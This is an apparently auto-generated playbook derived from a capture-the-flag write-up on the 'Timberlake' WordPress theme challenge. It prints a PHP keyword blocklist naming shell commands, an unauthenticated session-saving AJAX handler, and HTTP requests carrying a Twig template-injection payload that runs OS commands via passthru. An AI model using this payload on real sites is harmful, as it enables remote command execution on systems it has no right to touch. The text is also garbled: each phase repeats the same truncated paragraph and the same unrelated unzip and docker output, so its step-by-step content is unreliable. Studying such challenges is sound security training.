# Timberlake

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-6563E4F6199D20E3`
> Repository: siunam321/CTF-Writeups
> Original path: Patchstack-WCUS-Capture-The-Flag/Timberlake/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/Timberlake/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

22 solves / 559 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Concept

22 solves / 559 points Overall difficulty for me (From 1-10 stars): ★★☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Timberlake and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

file, docker

## Phases

### enumeration: Enumeration

Index page: Huh, pretty cool theme. Let's find out the vulnerability in this challenge! In this challenge, we can download a file: In this theme, timberlake-theme, the home page template in timberlake-theme/index.php uses class Timber and PHP template engine Twig to render a template file from timberlake-theme/templates/template-home.twig: However, class Timber is not defined in this theme. After a quick searching for the class name, we can know that this theme is depended on a plugin called Tim

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:49(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:52(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: timberlake-theme/
  inflating: timberlake-theme/style.css  
  inflating: timberlake-theme/index.php  
  inflating: timberlake-theme/functions.php  
   creating: timberlake-theme/libs/
  inflating: timberlake-theme/libs/Autoloader.php  
  [...]
   creating: timberlake-theme/images/
  inflating: timberlake-theme/images/gan.png  
  inflating: timberlake-theme/script.js  
   creating: timberlake-theme/templates/
  inflating: timberlake-theme/templates/template-home.twig  
  inflating: timberlake-theme/screenshot.png
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:21:46(HKT)]
└> docker compose run --rm wpcli plugin install timber-library --activate
[...]
Plugin installed successfully.
Activating 'timber-library'...
Plugin 'timber-library' activated.
Success: Installed 1 of 1 plugins.
...

### enumeration: Enumeration (command 2)

Index page: Huh, pretty cool theme. Let's find out the vulnerability in this challenge! In this challenge, we can download a file: In this theme, timberlake-theme, the home page template in timberlake-theme/index.php uses class Timber and PHP template engine Twig to render a template file from timberlake-theme/templates/template-home.twig: However, class Timber is not defined in this theme. After a quick searching for the class name, we can know that this theme is depended on a plugin called Tim

```php
function is_valid_template($content) {
    $pattern = '/\b(filter|system|cat|bash|bin|exec|_self|env|dump|app|sort|tac|file_excerpt|\/bin|FILENAME)\b/i';
    if (preg_match($pattern, $content)) {
        return false;
    } else {
        return true;
    }
}

function validate($filename) {
    $fullPath = Timber::$dirname[0] . '/' . $filename;
    // Thanks to a report from Patchstack Researcher Darius Sveikauskas we are now validating both the file names and the content.
    if ([...]) {
        if([...]) {
            if(is_valid_template(file_get_contents($fullPath)) === true) {
                return 1;             
            }
        }
    }
    return 0;
}
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:49(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:52(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: timberlake-theme/
  inflating: timberlake-theme/style.css  
  inflating: timberlake-theme/index.php  
  inflating: timberlake-theme/functions.php  
   creating: timberlake-theme/libs/
  inflating: timberlake-theme/libs/Autoloader.php  
  [...]
   creating: timberlake-theme/images/
  inflating: timberlake-theme/images/gan.png  
  inflating: timberlake-theme/script.js  
   creating: timberlake-theme/templates/
  inflating: timberlake-theme/templates/template-home.twig  
  inflating: timberlake-theme/screenshot.png
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:21:46(HKT)]
└> docker compose run --rm wpcli plugin install timber-library --activate
[...]
Plugin installed successfully.
Activating 'timber-library'...
Plugin 'timber-library' activated.
Success: Installed 1 of 1 plugins.
...

### enumeration: Enumeration (command 3)

Index page: Huh, pretty cool theme. Let's find out the vulnerability in this challenge! In this challenge, we can download a file: In this theme, timberlake-theme, the home page template in timberlake-theme/index.php uses class Timber and PHP template engine Twig to render a template file from timberlake-theme/templates/template-home.twig: However, class Timber is not defined in this theme. After a quick searching for the class name, we can know that this theme is depended on a plugin called Tim

```php
function save_session() {
    start_session();
    if (isset($_REQUEST['session_data'])) {
        $_SESSION['session_data'] = stripslashes($_REQUEST['session_data']);
        wp_send_json_success('Data is saved to session.');
    } else {
        wp_send_json_error('Some error happened.');
    }
}
add_action('wp_ajax_save_session', 'save_session');
add_action('wp_ajax_nopriv_save_session', 'save_session');
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:49(HKT)]
└> file attachment.zip 
attachment.zip: Zip archive data, at least v2.0 to extract, compression method=store
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:04:52(HKT)]
└> unzip attachment.zip 
Archive:  attachment.zip
   creating: timberlake-theme/
  inflating: timberlake-theme/style.css  
  inflating: timberlake-theme/index.php  
  inflating: timberlake-theme/functions.php  
   creating: timberlake-theme/libs/
  inflating: timberlake-theme/libs/Autoloader.php  
  [...]
   creating: timberlake-theme/images/
  inflating: timberlake-theme/images/gan.png  
  inflating: timberlake-theme/script.js  
   creating: timberlake-theme/templates/
  inflating: timberlake-theme/templates/template-home.twig  
  inflating: timberlake-theme/screenshot.png
...
┌[siunam♥Mercury]-(~/ctf/Patchstack-WCUS-Capture-The-Flag/Timberlake)-[2024.09.22|14:21:46(HKT)]
└> docker compose run --rm wpcli plugin install timber-library --activate
[...]
Plugin installed successfully.
Activating 'timber-library'...
Plugin 'timber-library' activated.
Success: Installed 1 of 1 plugins.
...

### exploitation: Exploitation

In order to pass all the checks in function validate, we need to fulfill the following requirements: 1. The template filename must not be the blacklisted file extension. (This check is completely useless) 2. The template file's content must include the Twig template string literal, such as {{.*?}} 3. The template file's content must not include the blacklisted keywords According to PayloadsAllTheThings, we can use function map and passthru to execute OS commands, as they're not included in the k

Documented artifact:
GET /wp-admin/admin-ajax.php?action=save_session&session_data={{['id']|map('passthru')}} HTTP/1.1
Host: localhost

**Expected:** {{['id']|map('passthru')}}

### exploitation: Exploitation (command 2)

In order to pass all the checks in function validate, we need to fulfill the following requirements: 1. The template filename must not be the blacklisted file extension. (This check is completely useless) 2. The template file's content must include the Twig template string literal, such as {{.*?}} 3. The template file's content must not include the blacklisted keywords According to PayloadsAllTheThings, we can use function map and passthru to execute OS commands, as they're not included in the k

Documented artifact:
GET /?page=sess_f5pel0q0csj7mu403bvl6c9rrk HTTP/1.1
Host: localhost

**Expected:** {{['id']|map('passthru')}}

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Patchstack-WCUS-Capture-The-Flag/Timberlake/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Patchstack-WCUS-Capture-The-Flag/Timberlake/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
